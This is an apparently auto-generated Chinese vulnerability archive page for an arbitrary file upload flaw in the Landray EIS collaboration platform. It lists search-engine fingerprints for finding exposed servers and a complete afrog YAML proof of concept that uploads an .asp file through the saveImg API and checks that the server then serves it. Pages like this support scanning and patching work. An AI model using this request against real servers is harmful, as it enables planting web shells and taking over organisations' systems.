---
title: 'landray-eis-saveimg-fileupload: 蓝凌EIS智慧协同平台任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landary-eis-saveimg-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/aTF_NmnFdo7NHbo53OkTtllzmL7r9MQxbQQWle4pql0FgQBzPWJz1Zv4CHBki1Tj_M6XTsFTPeb9emSMKuM7flf_8k7Ffb92sLwTUts1cSdshRVcldxXhsUJPH_AkcZFv1QBR2tuXnc
references:
- https://www.cnblogs.com/pursue-security/p/17764640.html
- https://github.com/zan8in/pocwiki/blob/main/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0saveImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%93%9D%E5%87%8CEIS-%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0-api.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://buaq.net/go-191886.html
- https://blog.csdn.net/zkaqlaoniao/article/details/134037092
- https://cn-sec.com/archives/2143060.html
- https://www.ctfiot.com/140313.html
- https://cn-sec.com/archives/2176306.html
- https://stack.chaitin.com/poc/detail/3640
- https://cn-sec.com/archives/2132613.html
---

# landray-eis-saveimg-fileupload: 蓝凌EIS智慧协同平台任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aTF_NmnFdo7NHbo53OkTtllzmL7r9MQxbQQWle4pql0FgQBzPWJz1Zv4CHBki1Tj_M6XTsFTPeb9emSMKuM7flf_8k7Ffb92sLwTUts1cSdshRVcldxXhsUJPH_AkcZFv1QBR2tuXnc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: icon_hash="953405444"zoomeye: app:"蓝凌EIS智慧协同平台"

## PoC

```yaml
id: landray-eis-saveimg-fileupload

info:
  name: 蓝凌EIS智慧协同平台任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: icon_hash="953405444"
    zoomeye: app:"蓝凌EIS智慧协同平台"
  tags: landray,fileupload
  created: 2023/10/18

set:
  randstr: randomLowercase(10)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /eis/service/api.aspx?action=saveImg
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"filename=\"{{randstr}}.asp\"\r\n\
        Content-Type: text/html\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'/files/editor_img')
    output:
      filename: string(response.body)
  r1:
    request:
      method: GET
      path: /{{filename}}
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_landray-eis-saveimg-fileupload-蓝凌eis智慧协同平台任意文件上传.yaml`](../../pocs/2025/2025_landray-eis-saveimg-fileupload-蓝凌eis智慧协同平台任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landary-eis-saveimg-fileupload.yaml
- https://www.cnblogs.com/pursue-security/p/17764640.html
- https://github.com/zan8in/pocwiki/blob/main/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0saveImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%93%9D%E5%87%8CEIS-%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0-api.aspx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://buaq.net/go-191886.html
- https://blog.csdn.net/zkaqlaoniao/article/details/134037092
- https://cn-sec.com/archives/2143060.html
- https://www.ctfiot.com/140313.html
- https://cn-sec.com/archives/2176306.html
- https://stack.chaitin.com/poc/detail/3640
- https://cn-sec.com/archives/2132613.html
